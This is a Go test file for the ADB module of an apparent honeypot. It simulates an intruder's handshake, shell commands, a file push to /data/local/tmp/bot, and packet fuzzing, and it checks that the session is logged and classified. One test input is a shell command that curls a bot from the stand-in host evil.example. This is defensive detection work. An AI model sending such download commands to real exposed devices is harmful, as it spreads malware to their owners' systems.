package adb

import (
	"bytes"
	"context"
	"encoding/binary"
	"encoding/json"
	"net"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/nectar-honeypot/nectar/internal/app"
	"github.com/nectar-honeypot/nectar/internal/classify"
	"github.com/nectar-honeypot/nectar/internal/config"
	"github.com/nectar-honeypot/nectar/internal/core"
	"github.com/nectar-honeypot/nectar/internal/honeycreds"
	"github.com/nectar-honeypot/nectar/internal/identity"
	"github.com/nectar-honeypot/nectar/internal/limits"
	"github.com/nectar-honeypot/nectar/internal/tarpit"
	"github.com/nectar-honeypot/nectar/internal/telemetry"
)

type captureSink struct {
	mu     sync.Mutex
	events []telemetry.Event
}

func (s *captureSink) Emit(e telemetry.Event) {
	s.mu.Lock()
	s.events = append(s.events, e)
	s.mu.Unlock()
}

func (s *captureSink) snapshot() []telemetry.Event {
	s.mu.Lock()
	defer s.mu.Unlock()
	out := make([]telemetry.Event, len(s.events))
	copy(out, s.events)
	return out
}

type testEnv struct {
	deps  *app.Deps
	sink  *captureSink
	store *telemetry.Store
	mod   *Module
	stop  func()
}

func newTestEnv(t *testing.T, mc config.ModuleConfig) *testEnv {
	t.Helper()
	dir := t.TempDir()

	cfg := config.Default()
	cfg.DataDir = dir
	cfg.Limits.MaxConnectionDuration.SSH = 30 * time.Second

	id, err := identity.LoadOrCreate(dir, "iot-edge-gateway", false)
	if err != nil {
		t.Fatalf("identity.LoadOrCreate: %v", err)
	}

	seeder := core.NewSeeder([]byte("0123456789abcdef0123456789abcdef"), nil)
	gen, err := core.NewEngine(seeder)
	if err != nil {
		t.Fatalf("core.NewEngine: %v", err)
	}

	store, err := telemetry.OpenStore(filepath.Join(dir, "nectar.db"))
	if err != nil {
		t.Fatalf("telemetry.OpenStore: %v", err)
	}

	sink := &captureSink{}
	creds := honeycreds.New(seeder, sink, store)
	lim := limits.New(limits.Config{
		MaxConnPerIP:       10,
		MaxConnPerSubnet24: 50,
		GlobalMaxConn:      100,
		MaxLongStreams:     20,
	})

	deps := &app.Deps{
		Cfg:      cfg,
		Identity: id,
		Seeder:   seeder,
		Gen:      gen,
		Sink:     sink,
		Store:    store,
		Creds:    creds,
		Limits:   lim,
		Tarpit:   tarpit.NewController(),
		Tracker:  classify.NewTracker(),
	}

	if mc.Bind == "" {
		mc.Bind = "127.0.0.1:0"
	}
	if mc.Port == 0 {
		mc.Port = defaultPort
	}

	mod := New(deps, mc).(*Module)
	ctx, cancel := context.WithCancel(context.Background())

	errCh := make(chan error, 1)
	go func() {
		errCh <- mod.Start(ctx)
	}()

	deadline := time.Now().Add(5 * time.Second)
	for mod.Addr() == "" && time.Now().Before(deadline) {
		time.Sleep(10 * time.Millisecond)
	}
	if mod.Addr() == "" {
		cancel()
		_ = store.Close()
		t.Fatal("adb module failed to bind listener")
	}

	stop := func() {
		cancel()
		select {
		case err := <-errCh:
			if err != nil {
				t.Errorf("module Start returned error: %v", err)
			}
		case <-time.After(5 * time.Second):
			t.Error("module Start did not stop in time")
		}
		_ = store.Close()
	}

	return &testEnv{
		deps:  deps,
		sink:  sink,
		store: store,
		mod:   mod,
		stop:  stop,
	}
}

func waitForSessions(t *testing.T, store *telemetry.Store, want int) []telemetry.ShellSession {
	t.Helper()
	deadline := time.Now().Add(5 * time.Second)
	for time.Now().Before(deadline) {
		sessions, err := store.ListSessions(10)
		if err != nil {
			t.Fatalf("ListSessions: %v", err)
		}
		if len(sessions) >= want {
			return sessions
		}
		time.Sleep(15 * time.Millisecond)
	}
	sessions, _ := store.ListSessions(10)
	t.Fatalf("timed out waiting for %d sessions, got %d", want, len(sessions))
	return nil
}

func TestADBBinaryShellCommandAndForensics(t *testing.T) {
	env := newTestEnv(t, config.ModuleConfig{Enabled: true})
	defer env.stop()

	conn, err := net.DialTimeout("tcp", env.mod.Addr(), 3*time.Second)
	if err != nil {
		t.Fatalf("net.Dial: %v", err)
	}
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(10 * time.Second))

	// 1. Send CNXN handshake.
	if err := WritePacket(conn, CmdCNXN, ProtocolVersion, DefaultMaxData, []byte("host::features=shell_v2\x00")); err != nil {
		t.Fatalf("WritePacket(CNXN): %v", err)
	}
	resp, err := ParsePacket(conn)
	if err != nil {
		t.Fatalf("ParsePacket(CNXN): %v", err)
	}
	if resp.Command != CmdCNXN {
		t.Fatalf("expected CNXN response, got 0x%08x", resp.Command)
	}
	if !strings.Contains(string(resp.Data), "ro.product.model=NV-Edge-400") {
		t.Fatalf("unexpected CNXN banner: %q", string(resp.Data))
	}

	// 2. Send OPEN shell:uname -a; curl http://evil.example/bot
	const clientStreamID uint32 = 42
	cmdDest := "shell:uname -a; curl http://evil.example/bot\x00"
	if err := WritePacket(conn, CmdOPEN, clientStreamID, 0, []byte(cmdDest)); err != nil {
		t.Fatalf("WritePacket(OPEN): %v", err)
	}

	// Expect OKAY.
	okayPkt, err := ParsePacket(conn)
	if err != nil {
		t.Fatalf("ParsePacket(OKAY): %v", err)
	}
	if okayPkt.Command != CmdOKAY || okayPkt.Arg1 != clientStreamID {
		t.Fatalf("expected OKAY for stream %d, got cmd=0x%08x arg0=%d arg1=%d", clientStreamID, okayPkt.Command, okayPkt.Arg0, okayPkt.Arg1)
	}

	// Collect WRTE chunks until CLSE.
	var output bytes.Buffer
	var sawCLSE bool
	for {
		pkt, err := ParsePacket(conn)
		if err != nil {
			t.Fatalf("ParsePacket(loop): %v", err)
		}
		if pkt.Command == CmdWRTE {
			output.Write(pkt.Data)
			_ = WritePacket(conn, CmdOKAY, clientStreamID, pkt.Arg0, nil)
			continue
		}
		if pkt.Command == CmdCLSE {
			sawCLSE = true
			break
		}
		t.Fatalf("unexpected packet cmd=0x%08x while reading shell output", pkt.Command)
	}
	if !sawCLSE {
		t.Fatal("expected CLSE after one-shot shell command")
	}
	outStr := output.String()
	if !strings.Contains(outStr, "Linux") {
		t.Fatalf("expected uname output containing Linux, got %q", outStr)
	}

	// 3. Test unsupported destination -> CLSE.
	if err := WritePacket(conn, CmdOPEN, 99, 0, []byte("framebuffer:\x00")); err != nil {
		t.Fatalf("WritePacket(OPEN unsupported): %v", err)
	}
	clsePkt, err := ParsePacket(conn)
	if err != nil {
		t.Fatalf("ParsePacket(CLSE unsupported): %v", err)
	}
	if clsePkt.Command != CmdCLSE || clsePkt.Arg1 != 99 {
		t.Fatalf("expected CLSE for unsupported dest, got cmd=0x%08x arg1=%d", clsePkt.Command, clsePkt.Arg1)
	}

	_ = conn.Close()

	// Verify ShellSession persistence.
	sessions := waitForSessions(t, env.store, 1)
	sess, ok, err := env.store.GetSession(sessions[0].SessionID)
	if err != nil || !ok {
		t.Fatalf("GetSession: ok=%v err=%v", ok, err)
	}
	if sess.Protocol != "adb" {
		t.Fatalf("expected protocol=adb, got %q", sess.Protocol)
	}
	if !strings.Contains(string(sess.IntentsJSON), "download_attempt") {
		t.Fatalf("expected download_attempt intent, got %s", string(sess.IntentsJSON))
	}
	if !strings.Contains(string(sess.IOCsJSON), "http://evil.example/bot") {
		t.Fatalf("expected URL IOC http://evil.example/bot, got %s", string(sess.IOCsJSON))
	}

	// Validate asciicast v2 header.
	lines := strings.Split(strings.TrimSpace(string(sess.Cast)), "\n")
	if len(lines) < 2 {
		t.Fatalf("expected asciicast v2 content, got %d lines", len(lines))
	}
	var hdr map[string]any
	if err := json.Unmarshal([]byte(lines[0]), &hdr); err != nil {
		t.Fatalf("invalid cast header JSON: %v", err)
	}
	if v, _ := hdr["version"].(float64); v != 2 {
		t.Fatalf("expected asciicast version 2, got %v", hdr["version"])
	}

	// Verify telemetry events (command + session_end).
	var sawCmd, sawEnd bool
	for _, ev := range env.sink.snapshot() {
		if ev.Protocol != "adb" {
			continue
		}
		if ev.Type == "command" {
			sawCmd = true
		}
		if ev.Type == "session_end" {
			sawEnd = true
		}
	}
	if !sawCmd || !sawEnd {
		t.Fatalf("expected adb telemetry events command=%v session_end=%v", sawCmd, sawEnd)
	}
}

func TestADBInteractiveShellAndSync(t *testing.T) {
	env := newTestEnv(t, config.ModuleConfig{Enabled: true})
	defer env.stop()

	conn, err := net.DialTimeout("tcp", env.mod.Addr(), 3*time.Second)
	if err != nil {
		t.Fatalf("net.Dial: %v", err)
	}
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(10 * time.Second))

	// CNXN
	if err := WritePacket(conn, CmdCNXN, ProtocolVersion, DefaultMaxData, []byte("host::\x00")); err != nil {
		t.Fatalf("CNXN: %v", err)
	}
	if _, err := ParsePacket(conn); err != nil {
		t.Fatalf("CNXN resp: %v", err)
	}

	// Interactive shell:
	const shellStream uint32 = 10
	if err := WritePacket(conn, CmdOPEN, shellStream, 0, []byte("shell:\x00")); err != nil {
		t.Fatalf("OPEN shell: %v", err)
	}
	okayPkt, err := ParsePacket(conn)
	if err != nil || okayPkt.Command != CmdOKAY {
		t.Fatalf("expected OKAY for interactive shell, got %+v err=%v", okayPkt, err)
	}
	localShellID := okayPkt.Arg0

	// Initial prompt WRTE.
	promptPkt, err := ParsePacket(conn)
	if err != nil || promptPkt.Command != CmdWRTE {
		t.Fatalf("expected initial prompt WRTE, got %+v err=%v", promptPkt, err)
	}

	// Send WRTE "id\n".
	if err := WritePacket(conn, CmdWRTE, shellStream, localShellID, []byte("id\n")); err != nil {
		t.Fatalf("WRTE id: %v", err)
	}
	// Expect OKAY, then WRTE with output, then WRTE with prompt.
	ack, err := ParsePacket(conn)
	if err != nil || ack.Command != CmdOKAY {
		t.Fatalf("expected OKAY after WRTE, got %+v err=%v", ack, err)
	}
	idOut, err := ParsePacket(conn)
	if err != nil || idOut.Command != CmdWRTE || !strings.Contains(string(idOut.Data), "uid=0(root)") {
		t.Fatalf("expected id output WRTE, got cmd=0x%08x data=%q err=%v", idOut.Command, string(idOut.Data), err)
	}
	// Consume next prompt.
	if _, err := ParsePacket(conn); err != nil {
		t.Fatalf("expected next prompt WRTE: %v", err)
	}

	// Close shell stream.
	if err := WritePacket(conn, CmdCLSE, shellStream, localShellID, nil); err != nil {
		t.Fatalf("CLSE shell: %v", err)
	}
	if _, err := ParsePacket(conn); err != nil {
		t.Fatalf("CLSE ack: %v", err)
	}

	// Sync stream test.
	const syncStream uint32 = 11
	if err := WritePacket(conn, CmdOPEN, syncStream, 0, []byte("sync:\x00")); err != nil {
		t.Fatalf("OPEN sync: %v", err)
	}
	syncOkay, err := ParsePacket(conn)
	if err != nil || syncOkay.Command != CmdOKAY {
		t.Fatalf("expected OKAY for sync:, got %+v err=%v", syncOkay, err)
	}
	localSyncID := syncOkay.Arg0

	// Send sync SEND request for /data/local/tmp/bot,0755.
	target := "/data/local/tmp/bot,0755"
	sendPayload := make([]byte, 8+len(target))
	copy(sendPayload[0:4], "SEND")
	binary.LittleEndian.PutUint32(sendPayload[4:8], uint32(len(target)))
	copy(sendPayload[8:], target)
	if err := WritePacket(conn, CmdWRTE, syncStream, localSyncID, sendPayload); err != nil {
		t.Fatalf("WRTE sync SEND: %v", err)
	}
	if pkt, err := ParsePacket(conn); err != nil || pkt.Command != CmdOKAY {
		t.Fatalf("expected OKAY for sync SEND, got %+v err=%v", pkt, err)
	}

	_ = conn.Close()

	sessions := waitForSessions(t, env.store, 1)
	if len(sessions) != 1 {
		t.Fatalf("expected 1 saved session, got %d", len(sessions))
	}
}

func TestParsePacketBoundsAndMagic(t *testing.T) {
	// Bad magic.
	var badMagic [HeaderSize]byte
	binary.LittleEndian.PutUint32(badMagic[0:4], CmdCNXN)
	binary.LittleEndian.PutUint32(badMagic[20:24], 0xdeadbeef)
	if _, err := ParsePacket(bytes.NewReader(badMagic[:])); err == nil {
		t.Fatal("expected error for invalid magic")
	}

	// Oversized payload (> 256 KB).
	var oversized [HeaderSize]byte
	binary.LittleEndian.PutUint32(oversized[0:4], CmdWRTE)
	binary.LittleEndian.PutUint32(oversized[12:16], MaxPayloadBytes+1)
	binary.LittleEndian.PutUint32(oversized[20:24], CmdWRTE^0xffffffff)
	if _, err := ParsePacket(bytes.NewReader(oversized[:])); err == nil {
		t.Fatal("expected error for payload > MaxPayloadBytes")
	}
}

func FuzzParsePacket(f *testing.F) {
	// Seed valid CNXN packet.
	var valid bytes.Buffer
	_ = WritePacket(&valid, CmdCNXN, ProtocolVersion, DefaultMaxData, []byte("host::\x00"))
	f.Add(valid.Bytes())

	// Seed valid OPEN packet.
	var openBuf bytes.Buffer
	_ = WritePacket(&openBuf, CmdOPEN, 1, 0, []byte("shell:id\x00"))
	f.Add(openBuf.Bytes())

	// Seed oversized header.
	var oversized [HeaderSize]byte
	binary.LittleEndian.PutUint32(oversized[0:4], CmdWRTE)
	binary.LittleEndian.PutUint32(oversized[12:16], MaxPayloadBytes+100)
	binary.LittleEndian.PutUint32(oversized[20:24], CmdWRTE^0xffffffff)
	f.Add(oversized[:])

	// Seed short / empty inputs.
	f.Add([]byte{})
	f.Add([]byte{0x43, 0x4e, 0x58, 0x4e})

	f.Fuzz(func(t *testing.T, data []byte) {
		pkt, err := ParsePacket(bytes.NewReader(data))
		if err != nil {
			return
		}
		if pkt.Magic != (pkt.Command ^ 0xffffffff) {
			t.Fatalf("accepted packet with invalid magic: cmd=0x%08x magic=0x%08x", pkt.Command, pkt.Magic)
		}
		if pkt.DataLength > MaxPayloadBytes || uint32(len(pkt.Data)) != pkt.DataLength {
			t.Fatalf("invalid payload length: declared=%d actual=%d", pkt.DataLength, len(pkt.Data))
		}
	})
}
